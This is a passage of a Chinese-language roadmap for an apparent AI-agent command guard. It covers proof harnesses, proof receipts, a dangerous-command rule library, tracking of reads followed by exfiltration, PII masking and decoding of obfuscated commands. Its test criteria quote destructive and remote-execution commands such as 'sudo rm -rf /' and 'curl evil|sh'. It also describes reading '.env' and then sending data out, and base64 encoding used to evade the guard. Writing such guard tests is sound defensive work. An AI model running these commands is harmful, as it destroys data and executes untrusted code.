- [x] **11.1 `kani/parse_harness.rs` 不可信输入解析不 panic**（P3）｜依赖：2.1｜来源：**必须新写** harness（Kani 官方写法）；被测解析对象语义借鉴 **laya-guard**。断言必返回 `Ok/Err`、字段不变量成立、无整数溢出。验收：`cargo kani` 通过；注入 `[i]` 越界给反例。
- [ ] **11.2 `kani/merge_harness.rs` 三态合并含 Block 必 Block**（P3）｜依赖：2.2｜来源：**assay** 语义 + Kani。验收：注入溢出/越界→反例失败。
- [ ] **11.3 `kani/decode_harness.rs` 解码 `checked_*` 不溢出**（P3）｜依赖：15.3｜来源：**必须新写** harness。base64/hex 长度计算用 `checked_*`。验收：`cargo kani` 通过并给通过结论。
- [ ] **11.4 离线预跑存档 `out/kani-report.txt`**（P3）｜依赖：11.1–11.3｜来源：**chime** 两段式存档。未装机则离线跑并存结论+反例样例随仓库提交。验收：报告含通过结论+至少一条反例样例。

---

## 12. P3-③ CI 化证明 + 机器可读 proof receipt

> **阶段 Done（EARS）**：CI 每次提交自动跑 Lean build+对账+Kani，任一失败即红且零退步；机器可读 receipt（证明/假设/不覆盖三栏）进 evidence 并可校验；门禁能红（负向自测）；P0 零退步。

- [ ] **12.1 【移植】google/anneal receipt 三栏 → `ProofReceipt` JSON**（P3）｜依赖：12.x 前置、10.x、11.x｜来源：**google/anneal** 的 receipt（proven/assumed/not_covered）+ TCB 结构。定义 `ProofReceipt{schema_version,policy_id,policy_version,source_hash,commit,lean,parity,kani,proven,assumed,not_covered,recorded_at}`（见 `design §2.3.5`）。验收：三栏齐备、结构可机器解析。
- [ ] **12.2 `scripts/gen-proof-receipt` 生成 + evidence 门禁校验**（P3）｜依赖：12.1｜来源：**moonpub** 的 evidence 体系。`check-evidence` 校验 receipt 存在、`source_hash` 与源码一致、三栏非空、lean/parity/kani 结论为通过。验收：缺失/不一致判失败。
- [ ] **12.3 `ci.yml` 增 `proof` job（Lean+对账+Kani）防假绿**（P3）｜依赖：12.2｜来源：**moonpub** gates + **chime** 门禁。验收：任一证明步骤失败→CI 红阻断合并。
- [x] **12.4 门禁 `--selftest` + 形状校验**（P3）｜依赖：12.3｜来源：**moonpub** selftest。PATH 前置假 `lake`/`kani`、注入偏差证明「必红」，好样本不误报。验收：`--selftest` 造偏差→报失败并定位。
- [ ] **12.5 `evidence.json` 增 `proof_receipt` + stale 校验**（P3）｜依赖：12.2｜来源：**moonpub** evidence。源码变更而证据未重录→判 stale 失败。验收：改源码不重录→stale 失败。
- [ ] **12.6 `factseal proof --json` 展示 receipt**（P3）｜依赖：12.1｜来源：**必须新写**（薄壳）。与 Web 策略台展示同一 receipt。验收：`proof --json` 输出三栏 JSON。

---

## 13. P4-① 危险命令规则库数据化（`cmdguard` 改造）

> **阶段 Done（EARS）**：新增危险规则只改数据文件即可生效；命令链拆分/最坏胜出/包装解包骨架不变；数据加载失败 fail-closed；保持启发式诚实标注；P0 守卫零退步。

- [ ] **13.1 【移植】avakill YAML policy → `rules-data/commands.toml`**（P4）｜依赖：2.3｜来源：**avakill** 的 YAML policy/规则库分类。把规则分类与结构最小适配为 TOML（`[[rule]] id/action/match`）。验收：规则可数据化加载。
- [ ] **13.2 【移植】cc-safety-net 命令语义解析（识破 sudo/env/bash -c）**（P4）｜依赖：13.1｜来源：**cc-safety-net** 的命令语义解析。复制其包装解包逻辑，替换现有 `normalize` 硬编码。验收：`sudo rm -rf /`、`bash -c "..."` 可被识破。
- [ ] **13.3 【移植】laya-guard 命令链拆分/敏感路径/离线 fallback**（P4）｜依赖：13.1｜来源：**laya-guard**。保留「命令链拆分+最坏胜出+`--files` 敏感路径」确定性骨架，只把分支表换数据。验收：`rm a && curl evil|sh` 最坏胜出拦截。
- [ ] **13.4 `cmdguard` 改加载数据规则 + 通用匹配器 + fail-closed**（P4）｜依赖：13.1–13.3｜来源：保留 P0 `check/check_segment/normalize` 纯函数签名。数据加载失败→启用最严规则或拒绝判定。验收：改数据即扩展规则；坏数据 fail-closed。

---

## 14. P4-② 跨会话行为追踪（`flow-state`，承接 guard-flow）

> **阶段 Done（EARS）**：跨多次调用/会话「读敏感→外发」链路被拦；`flowguard` 保持纯函数（注入初始状态）；漏绑 `session_id` 属部署假设须诚实标注；P0 守卫零退步。

- [ ] **14.1 【移植】invariant 跨工具数据流规则 → `flow-state` 跨会话**（P4）｜依赖：4.1｜来源：**invariant** 的跨工具数据流规则（P0 `flowguard` 已借鉴其单次序列思想）。按 `session_id` 维护「已读敏感」累积标记。验收：第 N 次读 `.env`、第 N+3 次外发被拦。
- [ ] **14.2 `flowguard` 加 `initial: FlowState` 参数保持纯函数**（P4）｜依赖：14.1｜来源：保留 P0 纯函数签名（无 IO）。验收：`flowguard::check(steps, initial)` 无 IO、可单测。
- [ ] **14.3 服务层 session 状态存储（文件/进程内 map）+ 漏绑诚实标注**（P4）｜依赖：14.1｜来源：**必须新写**。验收：会话状态可持久化；文档标注「session 绑定属部署假设」。

---

## 15. P4-③ PII 脱敏 + 防绕过解码

> **阶段 Done（EARS）**：含身份证明文→输出掩码；base64/编码危险命令→解码后再判并拦截；无法安全解码→fail-closed；PII/防绕过诚实标注为启发式；P0 零退步。

- [ ] **15.1 `pii` crate 识别（身份证/手机/银行卡 Luhn/凭据）+ 掩码/摘要**（P4）｜依赖：2.3｜来源：**必须新写**（纯函数，正则识别；无同类现成）。展示/留痕只存掩码或 SHA-256 摘要，明文永不入日志/展示/留痕。验收：含身份证明文→输出掩码。
- [ ] **15.2 `evidence` `canonical_encode` 前 PII 投影**（P4）｜依赖：15.1、1.3｜来源：复用 P0 `evidence`。敏感字段投影为摘要后再封签。验收：封签字节不含明文 PII。
- [ ] **15.3 `obfuscation` crate decode-then-decide（base64/hex/拼接/间接）**（P4）｜依赖：2.3｜来源：**必须新写**（纯函数）。识别可疑编码段→解码→对还原内容再跑 `cmdguard`/`flowguard`，多层有界递归。验收：base64 危险命令解码后拦截。
- [ ] **15.4 解码失败/超深度 fail-closed**（P4）｜依赖：15.3｜来源：**laya-guard** 离线 fallback 思路。识别到编码但解不出/超深度→block/review，不因解不出放行。验收：构造不可解码混淆→fail-closed。

---

## 16. P4-④ 前端加固 + Ed25519 证据签名 + 边界加固

> **阶段 Done（EARS）**：签名可验真可归责；PII 全链路脱敏；Web 启用 SRI/CSP 且无未签名外链；负金额/边界加固用例通过；P0 零退步。

- [ ] **16.1 【移植】roselet WASM 加载封装/工程 → `www`/`web` 前端加固（纯壳）**（P4）｜依赖：1A.1、1A.7｜来源：**roselet** 的 WASM 加载封装/工程化。仅借结构与加载封装，不引其后端；**保持前端纯壳**（业务逻辑全在 WASM，JS 只渲染 + 调用）。验收：WASM 加载稳健、加载失败明确降级不放行（fail-closed，绝不 JS 兜底判定）。
- [ ] **16.2 `web/`/`www/` SRI + CSP + 「前端无业务算法」静态断言**（P4）｜依赖：16.1、1A.8｜来源：**必须新写**（标准安全头）；静态断言复用 1A.8。`app.js/styles.css/*.wasm` 加 `integrity`；CSP `default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; object-src 'none'`；把 1A.8 的「页内无 `crypto.subtle`/`prevSeal`/手拼 canonical/收据」断言纳入 CI。验收：无未签名外链；资源被改浏览器拒载；页内无业务算法。
- [ ] **16.3 Ed25519 证据签名叠加在 `seal` 之上 + 密钥轮换**（P4）｜依赖：4.1、1.3｜来源：**必须新写**（`ed25519-dalek` 服务层/存证层）；签名对象为 seal 字节、叠加不替换（承接 **yucun** 可自验时间线思想）。`AuditRecord.signature=sign(priv,seal_bytes)`+`key_id`；`rotate` 生成新 `key_id` 旧公钥留验旧记录。验收：验签判定签发者真伪；篡改 seal 验签失败。
- [ ] **16.4 负金额/边界加固（`checked_mul` + 显式拒绝）**（P4）｜依赖：2.1｜来源：**Kani** 可证（承接 `decide_with_cap`）。`amount_cents` 解析用 `checked_mul` 防饱和掩盖溢出，上下限显式拒绝。验收：`i64::MAX`/负值边界不 panic、不误 allow。

---

## 17. P5-① 容器化 + 可复现构建 + 部署脚本/文档

> **阶段 Done（EARS）**：可复现构建产物/容器镜像；部署脚本与文档齐备（依赖/配置/升级/回滚）；钉死 toolchain+lock+镜像 digest；P0 零退步。

- [ ] **17.1 【移植】roselet/chime `rust-toolchain` + 多阶段 Dockerfile**（P5）｜依赖：2.3｜来源：**roselet** 工程化 / **chime** toolchain 锁。多阶段：`build`（固定 toolchain + `--locked`）→`runtime`（slim 仅二进制+静态 Web）。验收：`docker build` 可复现、产物附 SHA-256。
- [ ] **17.2 `deploy/compose`（server+sqlite 卷+可选 postgres+nginx）**（P5）｜依赖：9.1、4.1｜来源：**必须新写**。验收：compose 一键起、SQLite 卷持久化。
- [ ] **17.3 部署脚本 `init/start/upgrade/rollback` + `docs/DEPLOY.md`**（P5）｜依赖：17.2｜来源：**必须新写**。升级前自动备份、前向迁移、回滚退二进制+schema。验收：脚本按文档跑通升级/回滚。

---

## 18. P5-② 健康检查 / 限流 / 超时 + P99 基准 + 故障演练

> **阶段 Done（EARS）**：容器起后过健康检查才服务；未就绪/超限/超时 fail-closed；判定 P99 基准达标并入 CI；故障演练证明「零放行泄漏」；P0 零退步。

- [ ] **18.1 `/healthz` `/readyz` 探针 + 未就绪 fail-closed**（P5）｜依赖：9.1、4.1｜来源：**必须新写**。就绪=store 可达+active 策略已加载+proof 产物齐备；未就绪不进判定、被编排摘除。验收：store 不可达→readyz 失败且不服务。
- [ ] **18.2 `tower` 限流 + 超时（429/504 fail-closed）**（P5）｜依赖：9.2｜来源：**必须新写**。按租户/凭据限额；超限 429、超时 504，均不返回 allow。验收：超限/超时用例无 allow 泄漏。
- [ ] **18.3 `criterion` P99 基准 + `p99_report.json` 进 CI 门禁**（P5）｜依赖：9.1｜来源：**必须新写**。红线 native P99≤50ms、WASM≤100ms、≥100 QPS；超限判失败。验收：基准产出报告、CI 比较阈值零退步。
- [ ] **18.4 故障演练脚本 + 报告（无放行泄漏）**（P5）｜依赖：17.x、18.1–18.3｜来源：**google/anneal** 的 boundary-audit 方法论。注入 store 不可用/证明缺失/下游拒绝/限流/超时，断言无任何 allow 泄漏。验收：逐场景「零放行泄漏」报告可复核。

---

## 19. 横切：验证证据与门禁可信度（贯穿 P1–P5）

> **阶段 Done**：证据收据绑定 source_hash 且源码变更即 stale；门禁负向覆盖双向对账；自研门禁能红不误报；供应链三项扫描阻断；P0 五门禁零退步。

- [ ] **19.1 【移植】moonpub gates/evidence/gitleaks/pre-commit 全套**（P1）｜依赖：1.7｜来源：**moonpub**。接入 gates 清单/evidence 收据/gitleaks/pre-commit。验收：提交含疑似密钥被阻断。
- [ ] **19.2 证据收据扩展 `source_hash/test_count/coverage_floor/stale`**（P1）｜依赖：19.1｜来源：**moonpub**（对齐 `spec §8.6`）。证据单调性（新测试数不低于峰值，例外需理由）。验收：删测未声明理由→拒绝签发。
- [ ] **19.3 门禁负向覆盖双向对账 `coverage.toml`**（P1）｜依赖：19.1｜来源：**moonpub**。每个门禁登记负向样本，清单↔检查链一一对应。验收：新增门禁未登记负向样本→对账失败。
- [ ] **19.4 变异测试 + 零依赖属性测试**（P2）｜依赖：2.2、15.x｜来源：**moonpub** mutants。对 `merge_verdicts`/`parse` 关键分支变异，存活=失败；手写伪随机固定种子属性测试。验收：注入等价偏移→存活并判失败。
- [ ] **19.5 `gitleaks`/`cargo-deny`/`typos` 三项扫描**（P1）｜依赖：19.1｜来源：**moonpub**。验收：植入假密钥/未登记 action/错拼→对应检查失败。
- [ ] **19.6 发布产物 `sha256` + release-smoke**（P2）｜依赖：17.1｜来源：**moonpub**（对齐 `spec §5.10`）。验收：篡改资产→smoke 失败。
- [ ] **19.7 凭据/URL/错误去敏 + PII 掩码 + 媒体元数据剥离**（P1）｜依赖：15.1｜来源：**moonpub**（对齐 `spec §6.13`）。手写 Debug 掩码不泄露长度；媒体剥离 EXIF/GPS 残留阻断。验收：含 GPS 图片→剥离或阻断。

---

## 20. 最终验收与需求覆盖对照

> **阶段 Done**：`spec.md` 第 7 章每阶段 EARS Done 逐条核对通过；三端（+HTTP）一致；诚实边界与能力矩阵成文；需求 100% 映射到任务。

- [ ] **20.1 各阶段 Done（P1–P5 EARS）逐项核对**（P5）｜依赖：2.x–19.x｜来源：`spec §7.2`。验收：每阶段 Done 清单逐条有证据。
- [ ] **20.2 三端 + HTTP 一致性并入 e2e**（P2/P5）｜依赖：1A.9、9.5、10.3｜来源：**chime** golden 两段式 + P0 `e2e_parity`。含 Web 端经 WASM 导出的 canonical/seal/收据逐字节比对（1A.9）。验收：同笔 5 万退款经 CLI/MCP/Web/HTTP 结论 + 封签 **逐字节一致**。
- [ ] **20.3 诚实边界声明与能力 honesty 矩阵文档**（P5）｜依赖：12.1｜来源：**google/anneal** trust-review/boundary-audit + `design §3`。所有证明处标注「形式化只保证实现忠实与代码健壮，不保证规则本身合法」。验收：无「证明通过=合规无疑」表述。
- [ ] **20.4 需求覆盖对照表固化**（P5）｜依赖：全部｜来源：——。见下「需求覆盖对照」小节。验收：spec 第 6/8 章各条均能回指任务编号。

---

## 附 A：前 10 个「优先复用可最快提速」任务

> 这些任务**可直接复制/最小适配**现有资产，投入产出比最高，建议优先批量落地。

1. **1A.1–1A.10 Web 逻辑迁 WASM / 前端纯壳化**：直接复用 **roselet** 加载封装 + **assay** canonical/seal + P0 `core`/`evidence`/`receipt`，一次性清偿前端技术债、锁定三端逐字节一致——**本次最高优先、最先落地**（后续 P1/P2/P4 前端任务均以此为基座）。
2. **13.1 移植 avakill YAML policy → `rules-data/commands.toml`**：规则库整体搬运，改格式即可用。
3. **7.1 + 7.2 移植 avakill `setup` + laya-guard `install`**：一键装（写配置+备份+diff+撤销）直接复用成熟实现。
4. **13.2 移植 cc-safety-net 命令语义解析**：替换现有 `normalize` 硬编码，识破 sudo/env/bash -c。
5. **13.3 移植 laya-guard 命令链拆分/敏感路径/离线 fallback**：补齐最坏胜出骨架。
6. **12.1 移植 google/anneal receipt 三栏 → `ProofReceipt`**：三栏结构直接映射，P3 receipt 一步到位。
7. **10.1–10.3 移植 assay FiresSpec/Parity/ruleparity**：扩规则入 Lean+对账的范式现成。
8. **4.2 移植 yucun 哈希链结构验证 → `store` 链校验**：审计链校验逻辑直接搬。
9. **19.1 移植 moonpub gates/evidence/gitleaks/pre-commit**：门禁+证据体系整套接入。
10. **5.2 移植 avakill policy 解析 → `policy.toml` 强校验**：校验骨架最小适配。

## 附 B：需求覆盖对照

| 需求章节 | 对应任务组 |
|---|---|
| §0 基线 / 零退步 / P0 修正 | 1、1A、20.1 |
| §5.1 性能（P99） | 18.3 |
| §5.2 可靠性（fail-closed/三端一致） | 2.2、9.5、18.2、20.2 |
| §5.3 安全性（鉴权/租户/签名/防绕过/SRI-CSP） | 3.x、15.x、16.2、16.3 |
| §5.4 合规（持久留痕/可追溯/合规包） | 4.x、19.2 |
| §5.5 可维护性（日志/指标/追踪） | 6.x |
| §5.6 兼容性（版本化/迁移） | 2.6、4.5、5.1 |
| §5.7 形式化保证 / §6.2 双层证明 / P3 | 10.x、11.x、12.x、20.x |
| §5.8 前端 WASM / §6.9 Web 三屏 / 前端纯壳（§2.11） | 1.6、**1A.x**、5.6、7.4、16.1、16.2 |
| §5.9 证据与门禁 / §6.4 留痕 | 4.x、19.x |
| §5.10 供应链与发布 | 19.5、19.6、19.7 |
| §6.1 策略定义/版本/发布 | 5.x |
| §6.3 操作前判定（闸门核心） | 1.1–1.2、2.x、3.x、6.x |
| §6.5 鉴权与多租户 | 3.x |
| §6.6 配置中心与可观测 | 6.x |
| §6.7 真实集成与一键安装 | 7.x、8.x |
| §6.8 HTTP/OpenAPI + SDK | 9.x |
| §6.10 规则库/追踪/防绕过/签名 | 13.x、14.x、15.x、16.3 |
| §6.11 部署与可靠性 | 17.x、18.x |
| §6.12 本地优先与人工确认 | 1.x、7.x |
| §6.13 脱敏与合规包 | 15.x、19.7 |
| §7 分阶段路线图 Done | 20.1 |
| §8 数据约束 | 2.1、3.1、4.1、5.1 |
| 复用来源（assay/yucun/roselet/chime/moonpub/cc-safety-net/avakill/laya-guard/invariant/anneal） | 全文每任务「来源」标注 |

## 附录 C：架构决策新增任务

- [ ] **P4-签名.1** 服务层 Ed25519 签名证据包（`ed25519` crate；复用 `core::receipt` 内容 + anneal receipt 精神）
- [ ] **P4-锚定.1** 核心链锚定：`AuditEntry`/`receipt` 加 `chain_len`+`head_seal`；`verify(anchor)` 包含校验（复用现有 `evidence::chain`）
- [ ] **P4-完整性.1** 构建脚本注入 wasm sha256 → `web/integrity.json` + 前端加载前 fail-closed 比对（复用 roselet wasm 加载封装）
- [ ] **P2-服务端.1** 服务端权威判定 API（axum，服务层），客户端不承载权威（对应 design 附录 Z-4）

## 附录 D：来源补充任务（simple-zanzibar / qintopia-agent-os）

- [ ] **P1-3.x（鉴权）**：引入 `simple-zanzibar = "0.2.1"`（服务层），封装 `ZanzibarEngine`——租户/角色/资源 check/lookup/expand；schema DSL 定义 factseal 的 tenant/role/resource/relation。
- [ ] **P2/P4（治理）**：参考 `qintopia-agent-os` 的 registry(yaml)、agent allowed/forbidden、workflow、deploy smoke/rollback 结构（借结构，不搬 TS）。
- [ ] （可选）接 `release-please` 自动 changelog（借鉴 qintopia）。
